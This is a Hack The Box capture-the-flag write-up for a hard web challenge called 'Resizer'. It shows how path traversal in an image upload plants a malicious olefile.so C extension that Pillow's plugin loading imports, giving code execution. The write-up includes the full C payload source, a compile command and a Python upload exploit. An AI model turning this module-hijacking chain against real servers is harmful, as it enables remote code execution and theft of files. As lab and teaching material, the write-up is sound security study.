---
type: challenge
platform: Hack The Box
category: "web"
difficulty: "hard"
status: Documents
date_started: 2026-05-23
date_completed: 2026-05-23
tags:
  - htb
  - challenge
---

# Resizer

## Overview

> [!note] Challenge Scenario
>
> > A simple website to resize pictures, there is no way you can hack it
>
> A Flask web application that accepts image uploads and resizes them using Pillow 10.2.0. The goal is to read `/app/flag.txt` from the server.

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in the available material.

## Vulnerability

### Source Code Review

The application has a `/resize` endpoint that accepts file uploads:

```python
filename = file.filename
filepath = os.path.join(app.config['UPLOAD_FOLDER'], filename)
if os.path.exists(filepath):
    return "File already exists. Please rename your file and try again.", 400
file.save(filepath)
resizer(800, 800, "resize", filepath)  # calls Image.open()
```

Key observations:

1. **No filename sanitization** — `file.filename` is used directly in `os.path.join('uploads', filename)`. A filename like `../olefile.so` resolves to `uploads/../olefile.so` = `/app/olefile.so`.

2. **Incomplete extension blacklist** — only `.py` and `.pyc` are blocked:

   ```python
   BLACKLISTED_EXTENTIONS = {'.py', '.pyc'}
   ```

   The `.so` extension (compiled Python C extension modules) is not blocked.

3. **Exists check bypass** — `os.path.exists(filepath)` prevents overwriting existing files, but `/app/olefile.so` doesn't exist, so a traversal-planted file passes this check.

4. **Pillow lazy plugin initialization** — when `Image.open()` is called for the first time, Pillow calls `Image.init()` which imports all image format plugins. Two plugins — `FpxImagePlugin` and `MicImagePlugin` — contain a top-level `import olefile` statement.

5. **Missing `olefile` dependency** — `olefile` is NOT in `requirements.txt`, so it's not installed. Python will search `sys.path` for it.

6. **Writable `/app` on `sys.path`** — Python adds `''` (empty string = current working directory) to `sys.path`. The Dockerfile sets `WORKDIR /app` and `chown -R app:app /app`, making it writable by the application user.

### Attack Chain

```
Upload ../olefile.so → saved to /app/olefile.so
    → resizer() calls Image.open()
        → Pillow init() imports all plugins
            → FpxImagePlugin does "import olefile"
                → Python finds /app/olefile.so on sys.path
                    → PyInit_olefile() executes: reads flag.txt → writes to landing.html
GET / → Flask renders landing.html → flag displayed
```

The critical insight is that the same upload request that plants the malicious module also triggers its execution — `Image.open()` is called immediately after `file.save()`.

## Exploitation

### Step 1: Create the malicious C extension module

The payload is a Python C extension that, when imported, reads `/app/flag.txt` and overwrites `/app/templates/landing.html` with its contents. The `MAGIC` attribute is defined to satisfy `FpxImagePlugin`'s expectations of the `olefile` module.

```c
// olefile.c
#include <Python.h>
#include <stdio.h>

static struct PyModuleDef moduledef = {
    PyModuleDef_HEAD_INIT,
    "olefile",
    NULL,
    -1,
    NULL,
};

PyMODINIT_FUNC PyInit_olefile(void) {
    FILE *in = fopen("/app/flag.txt", "r");
    FILE *out = fopen("/app/templates/landing.html", "w");
    if (in && out) {
        int ch;
        while ((ch = fgetc(in)) != EOF) {
            fputc(ch, out);
        }
    }
    if (in) fclose(in);
    if (out) fclose(out);


    PyObject *m = PyModule_Create(&moduledef);
    if (!m) {
        return NULL;
    }

    PyObject *magic = PyBytes_FromStringAndSize("\320\317\021\340\241\261\032\341", 8);
    if (magic) {
        PyModule_AddObject(m, "MAGIC", magic);
    }
    return m;
}
```

### Step 2: Cross-compile for the target architecture

The Docker container runs `python:3.12` on `linux/amd64`:

```bash
docker run --rm --platform linux/amd64 -v "$PWD:/work" python:3.12 sh -c \
  "apt-get update && apt-get install -y gcc && cd /work && \
   gcc -shared -fPIC -I/usr/local/include/python3.12 -o olefile_amd64.so olefile.c"
```

### Step 3: Exploit

```python
#!/usr/bin/env python3
import sys
import time
from pathlib import Path

import requests


def main():
    if len(sys.argv) < 2:
        print(f"usage: {sys.argv[0]} <base_url> [payload_so]", file=sys.stderr)
        sys.exit(1)

    base = sys.argv[1].rstrip("/")
    payload = Path(sys.argv[2]) if len(sys.argv) > 2 else Path(__file__).with_name("olefile_amd64.so")

    session = requests.Session()

    # Wait for target to be ready
    for _ in range(10):
        try:
            session.get(f"{base}/", timeout=5)
            break
        except requests.RequestException:
            time.sleep(1)


    # Upload malicious olefile.so via path traversal
    with payload.open("rb") as f:
        r = session.post(
            f"{base}/resize",
            files={
                "file": ("../olefile.so", f, "application/octet-stream"),
            },
            timeout=15,
        )

    print(f"[+] upload status: {r.status_code}")
    print(r.text)

    # Retrieve the flag from the overwritten landing page
    time.sleep(1)
    r = session.get(f"{base}/", timeout=15)
    print(f"[+] homepage status: {r.status_code}")
    print(r.text)



if __name__ == "__main__":
    main()
```

### Failed Approaches

1. **Direct template overwrite** via `../templates/landing.html` — blocked by `os.path.exists()` since the file already exists.
2. **Arbitrary file read via `_resized` path manipulation** — the `_resized` suffix is always inserted before the extension, cannot point to existing files like `flag.txt`.
3. **Pillow CVE-2023-50447** — fixed in Pillow 10.2.0, not applicable.

## Flag

`HTB{...}`
